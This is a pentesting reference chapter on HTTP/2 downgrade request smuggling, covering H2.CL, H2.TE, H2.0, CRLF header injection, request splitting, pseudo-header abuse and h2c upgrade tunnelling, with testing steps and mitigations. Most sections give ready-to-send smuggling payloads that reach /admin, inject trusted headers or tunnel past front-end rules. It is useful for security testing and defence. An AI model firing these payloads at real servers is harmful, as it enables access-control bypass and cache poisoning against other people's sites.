# HTTP/2, Downgrade Desync & h2c

HTTP/2 was supposed to end request smuggling: its framing layer carries an **intrinsic,
unambiguous length**, so `Content-Length`/`Transfer-Encoding` are advisory at best. The
problem is that most edges still speak **HTTP/1.1 upstream** and therefore **downgrade**
inbound h2 to h1 — re-serializing your request into exactly the ambiguous format h2 was
meant to fix. Foundation: Kettle's
[HTTP/2: The Sequel is Always Worse](https://portswigger.net/research/http2) and the 2025
[HTTP/1.1 Must Die](https://portswigger.net/research/http1-must-die).

---

## 1. The downgrade pipeline (where the bug is)

```
client ──HTTP/2──▶  FRONT-END  ──(re-serialize to HTTP/1.1)──▶  BACK-END
                     downgrade proxy                            origin (h1)
```

During re-serialization the proxy must choose a body length for the h1 request. If it
**trusts an attacker-supplied `content-length`/`transfer-encoding` h2 header** instead of
the h2 frame length, the h1 request it emits is desynced relative to what the BE expects.
That is the whole H2.* family. ⚑ h2 is **case-sensitive, lowercase** for header names; you
set pseudo-headers (`:method`, `:path`, `:authority`, `:scheme`) not a request line.

**Mitigation that actually works:** speak HTTP/2 **end-to-end** (upstream h2). The 2025
paper lists HAProxy, F5 BIG-IP, Google Cloud, Imperva, and (experimentally) Apache as
supporting upstream h2; nginx, Akamai, CloudFront, and Fastly did not at publication.

---

## 2. H2.CL — smuggle via injected Content-Length

The h2 frame length is the truth; inject a *false* `content-length` so the downgraded h1
request under/over-states its body.
```
:method   POST
:path     /
:authority ‹TARGET›
:scheme   https
content-length   0

GET /admin HTTP/1.1
Host: ‹TARGET›
Foo: x
```
FE uses the real h2 length (the whole thing is request #1). On downgrade it emits an h1
request with `Content-Length: 0`, so the BE thinks the body is empty and treats
`GET /admin…` as the next request. ⚑ In Burp, use the **HTTP/2** tab and the Inspector to
add the `content-length` header *manually*; disable auto-length.

---

## 3. H2.TE — smuggle via injected Transfer-Encoding

Inject `transfer-encoding: chunked` as an h2 header; the downgrade carries it and the BE
chunk-parses.
```
:method   POST
:path     /
:authority ‹TARGET›
transfer-encoding   chunked

0

GET /admin HTTP/1.1
Host: ‹TARGET›
```
The BE ends the request at `0\r\n\r\n` and smuggles the rest. ⚑ H2.TE famously defeated
**AWS ALB Desync Guardian** where CL.TE was blocked (Thomas Stacey); the ALB forwarded the
h2 TE header verbatim.

---

## 4. H2.0 — downgraded request treated as zero-length

The proxy downgrades but emits **no** CL/TE (or the BE assumes zero body), so your "body"
becomes the next request — the h2 analogue of CL.0. This was the Cloudflare/Pingora class
(2025, Wannes Verwimp): an H2.0 desync behind Cloudflare enabled cache poisoning and open
redirects affecting sites beyond the target (~24M sites exposed; patched in hours, $7k).

---

## 5. HTTP/2 CRLF / header injection

h2 header names and values are opaque octet strings — they can legally *contain* `\r\n`.
If the downgrade proxy doesn't reject or encode CRLF, those bytes become **new header
lines** (or a new request) in the emitted h1 message.

**Inject a header (fold TE in):**
```
foo:  bar\r\ntransfer-encoding: chunked
```
After downgrade the BE sees two headers: `foo: bar` and `transfer-encoding: chunked`.

**Inject into the value of a trusted field** (e.g. a header the BE acts on):
```
x-forwarded-for:  127.0.0.1\r\nx-internal-auth: true
```

⚑ Test both **name** and **value** positions — some proxies validate values but not names
(and vice versa). HTTP Request Smuggler's h2 probes cover both.

---

## 6. HTTP/2 request splitting

Take CRLF injection all the way: put a full second request in a header value so one h2
frame becomes **two** h1 requests. No CL/TE juggling needed.
```
foo:  bar\r\n\r\nGET /admin HTTP/1.1\r\nHost: ‹TARGET›\r\nX-Ignore: x
```
The `\r\n\r\n` terminates the first request's headers; everything after is a complete
smuggled request the BE processes independently. This is the cleanest h2 primitive when
the proxy passes CRLF — you control the entire second request including its method, path,
Host, and body.

---

## 7. Pseudo-header abuse (`:method` / `:path` / `:authority` / `:scheme`)

The downgrade proxy builds the h1 request-line and `Host` from pseudo-headers. Malform them
to confuse routing or inject structure:

- **`:path` injection** — embed a space/CRLF so the emitted request-line carries extra
  tokens or a second line:
  ```
  :path   /x HTTP/1.1\r\nHost: ‹INTERNAL›\r\n\r\nGET /
  ```
- **`:authority` override** — set an internal vhost; if the proxy derives `Host` from
  `:authority` without validation, you reach internal apps (host-routing abuse, `06` F5).
  ```
  :authority   ‹INTERNAL-ONLY-VHOST›
  ```
- **`:method` oddities** — unusual methods (or a method with embedded whitespace) that the
  BE routes differently than the FE expects.
- **`:scheme` confusion** — mismatched scheme can flip cache keys or redirect logic.

⚑ Many proxies reject obviously-malformed pseudo-headers; the win is when validation is
*inconsistent* between the FE's acceptance and the h1 it emits.

---

## 8. h2c (HTTP/2 cleartext) upgrade smuggling

Distinct from downgrade: here you **tunnel** raw HTTP/2 past a proxy that only meant to
proxy HTTP/1.1. Send an `Upgrade: h2c` handshake; if the edge forwards the `Upgrade`/
`Connection` headers to an h2c-capable origin, you get a direct h2 tunnel to the BE and can
issue requests the FE's access controls never see.
```
GET / HTTP/1.1
Host: ‹TARGET›
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__
Connection: Upgrade, HTTP2-Settings
```
Then speak h2 over the upgraded connection (tool: **`h2csmuggler`**, `-x` to set the proxy
URL and tunnel requests). ⚑ h2c smuggling is **request tunnelling only** — you can't poison
*other* users' connections — but it still bypasses front-end path/auth rules and can enable
cache poisoning. Mitigation: strip `Upgrade` at the edge unless WebSocket is needed.
[Bishop Fox](https://bishopfox.com/blog/h2c-smuggling-request) ·
[Assetnote: h2c in the wild](https://assetnote.io/resources/research/h2c-smuggling-in-the-wild).

---

## 9. Testing HTTP/2 desync (practical)

1. **Confirm the edge speaks h2 to you** (`curl --http2`, Burp HTTP/2 tab).
2. **Determine if it downgrades** — inject a benign extra h2 header and look for it
   reflected/acted-on in a way that implies h1 re-serialization.
3. **Run HTTP Request Smuggler's HTTP/2 probes** (H2.CL, H2.TE, CRLF, splitting). Keep Burp
   from auto-fixing lengths.
4. **Prefer Burp Repeater** for h2 PoCs — it lets you add raw h2 headers (including ones
   with CRLF) and send on a single connection.
5. **Attribute responses** FE vs BE as always (`01` §6) and confirm the discrepancy changes
   request *parsing*, not just status.

⚑ Because upstream h2 is the real fix, a clean finding here is also your remediation
headline: **enable end-to-end HTTP/2 or reject ambiguous CL/TE during downgrade.**

> Next: `05-advanced-desync.md` for client-side, 0.CL/double-desync, RQP, tunnelling,
> connection-state, and Expect-based attacks.
